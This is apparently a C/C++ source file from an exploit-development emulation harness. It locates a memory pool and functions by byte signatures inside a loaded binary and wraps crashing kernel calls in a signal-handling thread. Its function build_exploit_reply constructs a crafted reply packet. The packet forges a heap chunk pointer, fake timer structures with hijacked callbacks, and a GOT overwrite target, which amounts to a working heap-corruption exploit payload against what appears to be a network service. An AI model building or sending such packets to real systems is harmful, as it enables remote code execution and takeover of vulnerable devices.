#include "emu.h"

// ── Pool Initialization ───────────────────────────────────────

void init_pool() {
    g_pool_addr = 0;
    for (uint64_t addr = 0x1800; addr < 0x1900; addr++) {
        if (g_base[addr] == 0x48 && g_base[addr+1] == 0x8D &&
            g_base[addr+2] == 0x3D && g_base[addr+7] == 0xE9) {
            int32_t disp;
            memcpy(&disp, g_base + addr + 3, 4);
            uint64_t pool_off = addr + 7 + disp;
            g_pool_addr = N_BASE + pool_off;
            break;
        }
    }
    if (!g_pool_addr) {
        for (uint64_t addr = 0x1000; addr < 0x3000; addr++) {
            if (g_base[addr] == 0x48 && g_base[addr+1] == 0x8D &&
                g_base[addr+2] == 0x3D) {
                int32_t disp;
                memcpy(&disp, g_base + addr + 3, 4);
                uint64_t pool_off = addr + 7 + disp;
                if (pool_off > 0x50000 && pool_off < 0x70000 &&
                    (g_base[addr+7] == 0xE9 || g_base[addr+7] == 0xFF)) {
                    g_pool_addr = N_BASE + pool_off;
                    break;
                }
            }
        }
    }
    if (!g_pool_addr) {
        printf("  Pool: NOT FOUND (using fallback 0x60188)\n");
        g_pool_addr = N_BASE + 0x60188;
    }

    g_pool_chunk0 = g_heap_ptr;
    uint32_t chunk_size = 0x8000;
    g_heap_ptr += 0x18 + chunk_size;
    memset((void *)g_pool_chunk0, 0, 0x18 + chunk_size);
    *(uint32_t *)(g_pool_chunk0 + 0x10) = chunk_size;

    uint8_t *pp = (uint8_t *)g_pool_addr;
    memset(pp, 0, 0x90);
    *(uint64_t *)(pp + 0x10) = g_pool_chunk0;
    *(uint64_t *)(pp + 0x18) = g_pool_chunk0;
    *(uint64_t *)(pp + 0x28) = g_pool_chunk0 + 0x18 + chunk_size;
    *(uint32_t *)(pp + 0x78) = chunk_size;

    printf("  Pool: chunk@0x%lx in pool@0x%lx\n", g_pool_chunk0, g_pool_addr);
}

void reset_pool() {
    uint8_t *pp = (uint8_t *)g_pool_addr;
    memset(pp, 0, 0x90);
    *(uint64_t *)(pp + 0x10) = g_pool_chunk0;
    *(uint64_t *)(pp + 0x18) = g_pool_chunk0;
    *(uint64_t *)(pp + 0x28) = g_pool_chunk0 + 0x18 + 0x8000;
    *(uint32_t *)(pp + 0x78) = 0x8000;
    memset((void *)g_pool_chunk0, 0, 0x20);
    *(uint32_t *)(g_pool_chunk0 + 0x10) = 0x8000;
}

// ── Packet Builder ────────────────────────────────────────────

size_t build_exploit_reply(uint8_t *pkt, size_t max_len,
                           uint32_t timer_mgr_off) {
    uint64_t N = N_BASE;
    uint64_t BUF = N + OFF.buf_recv;
    uint64_t TMR = N + timer_mgr_off;

    memset(pkt, 0, max_len);
    pkt[0] = 7; pkt[1] = 0xAA; pkt[2] = 0xBB; pkt[3] = 0xCC;

    size_t chunk_off = 0x64;
    uint64_t CHUNK = BUF + chunk_off;
    uint64_t T1 = BUF + chunk_off + 56 + 4;
    uint64_t T2 = T1 + 48 + 4;
    uint64_t NT = T2 + 48 + 4;

    uint64_t fd_val = TMR - 8;
    memcpy(pkt + chunk_off + 0, &fd_val, 8);
    memcpy(pkt + chunk_off + 8, &T1, 8);
    uint64_t f1 = BUF + 0x600, f2 = BUF + 0x700;
    memcpy(pkt + chunk_off + 0x20, &f1, 8);
    memcpy(pkt + chunk_off + 0x28, &f2, 8);

    size_t t1_off = chunk_off + 56 + 4;
    uint64_t t1_cb = N + OFF.build_request, t1_arg = CHUNK, zero = 0;
    memcpy(pkt + t1_off + 0, &T2, 8);
    memcpy(pkt + t1_off + 8, &T2, 8);
    memcpy(pkt + t1_off + 16, &zero, 8);
    memcpy(pkt + t1_off + 24, &t1_cb, 8);
    memcpy(pkt + t1_off + 32, &t1_arg, 8);

    size_t t2_off = t1_off + 48 + 4;
    uint64_t t2_exp = 0x0000FFFFFFFFFFFFULL;
    memcpy(pkt + t2_off + 0, &NT, 8);
    memcpy(pkt + t2_off + 8, &NT, 8);
    memcpy(pkt + t2_off + 16, &t2_exp, 8);
    uint64_t t2_cb = N + OFF.sendnotif;
    memcpy(pkt + t2_off + 24, &t2_cb, 8);
    memcpy(pkt + t2_off + 32, &CHUNK, 8);

    size_t nt_off = t2_off + 48 + 4;
    memcpy(pkt + nt_off + 8, &T2, 8);
    uint64_t nt_exp = 0xFFFFFFFFFFFFFFFFULL;
    memcpy(pkt + nt_off + 16, &nt_exp, 8);

    uint64_t got_addr = N + OFF.got_memset;
    memcpy(pkt + chunk_off + 0x348, &got_addr, 8);
    uint32_t txid = 0xAABBCC;
    memcpy(pkt + chunk_off + 0x370, &txid, 4);
    uint16_t sid_len = 22;
    memcpy(pkt + chunk_off + 0x396, &sid_len, 2);
    pkt[chunk_off + 0x39E] = 2;
    uint32_t one_be = htonl(1);
    memcpy(pkt + chunk_off + 0x3A0, &one_be, 4);
    uint64_t lt300 = 300, lt600 = 600;
    memcpy(pkt + chunk_off + 0x3C8, &lt300, 8);
    memcpy(pkt + chunk_off + 0x3D0, &lt600, 8);
    memset(pkt + chunk_off + 0x3D8, 0, 8);
    uint32_t state2 = 2;
    memcpy(pkt + chunk_off + 0x620, &state2, 4);
    memset(pkt + chunk_off + 0x66C, 0, 4);
    memset(pkt + chunk_off + 0x000, 0, 8);
    uint32_t flag1 = 1;
    memcpy(pkt + chunk_off + 0x014, &flag1, 4);
    memcpy(pkt + chunk_off + 0, &fd_val, 8);
    memcpy(pkt + chunk_off + 8, &T1, 8);
    memcpy(pkt + chunk_off + 0x20, &f1, 8);
    memcpy(pkt + chunk_off + 0x28, &f2, 8);

    size_t min_len = chunk_off + 0x628;
    if (min_len < 0x718) min_len = 0x718;
    if (min_len > max_len) min_len = max_len;
    return min_len;
}

// ── Function finders ──────────────────────────────────────────

uint32_t find_freechunk() {
    uint8_t dd_sig[] = {0xBE, 0xDD, 0x00, 0x00, 0x00};
    for (uint64_t addr = 0x8000; addr < g_code_end - 5; addr++) {
        if (memcmp(g_base + addr, dd_sig, 5) == 0) {
            for (uint64_t start = addr; start > addr - 0x60; start--) {
                if (g_base[start] == 0x55 && g_base[start+1] == 0x48 &&
                    g_base[start+2] == 0x89 && g_base[start+3] == 0xe5) {
                    printf("  FreeChunk found at 0x%lx\n", start);
                    return (uint32_t)start;
                }
            }
        }
    }
    printf("  FreeChunk NOT found\n");
    return 0;
}

uint32_t find_timer_tick() {
    uint8_t cst[] = {0xd3, 0x4d, 0x62, 0x10};
    uint32_t search_start = OFF.build_request > 0x10000 ? OFF.build_request - 0x10000 : 0;
    uint32_t search_end = OFF.build_request;
    for (uint64_t addr = search_start; addr + 4 < search_end; addr++) {
        if (memcmp(g_base + addr, cst, 4) == 0 &&
            addr >= 3 && g_base[addr-2] == 0x69) {
            for (uint64_t start = addr; start > addr - 0x100; start--) {
                if (g_base[start] == 0x55 && g_base[start+1] == 0x48 &&
                    g_base[start+2] == 0x89 && g_base[start+3] == 0xe5) {
                    printf("  timer_tick found at 0x%lx\n", start);
                    return (uint32_t)start;
                }
            }
        }
    }
    printf("  timer_tick NOT found\n");
    return 0;
}

// ── Kernel call thread wrapper ────────────────────────────────

static __thread sigjmp_buf t_kern_jmp;
static __thread KernCallArgs *t_kern_args;

void kern_call_sighandler(int sig, siginfo_t *si, void *) {
    if (t_kern_args) {
        t_kern_args->crashed = sig;
        t_kern_args->fault_addr = (uint64_t)si->si_addr;
        t_kern_args->done = 1;
        siglongjmp(t_kern_jmp, 1);
    }
    _exit(128 + sig);
}

void *kern_call_thread(void *arg) {
    auto *a = (KernCallArgs *)arg;
    t_kern_args = a;
    struct sigaction sa, old_segv, old_bus;
    sa.sa_sigaction = kern_call_sighandler;
    sa.sa_flags = SA_SIGINFO;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGSEGV, &sa, &old_segv);
    sigaction(SIGBUS, &sa, &old_bus);
    if (sigsetjmp(t_kern_jmp, 1) == 0) {
        typedef int (*traverse_fn)(int *, int, void *);
        a->rv = ((traverse_fn)a->fn)(a->mib, a->miblen, a->req);
    }
    a->done = 1;
    sigaction(SIGSEGV, &old_segv, NULL);
    sigaction(SIGBUS, &old_bus, NULL);
    t_kern_args = nullptr;
    return nullptr;
}
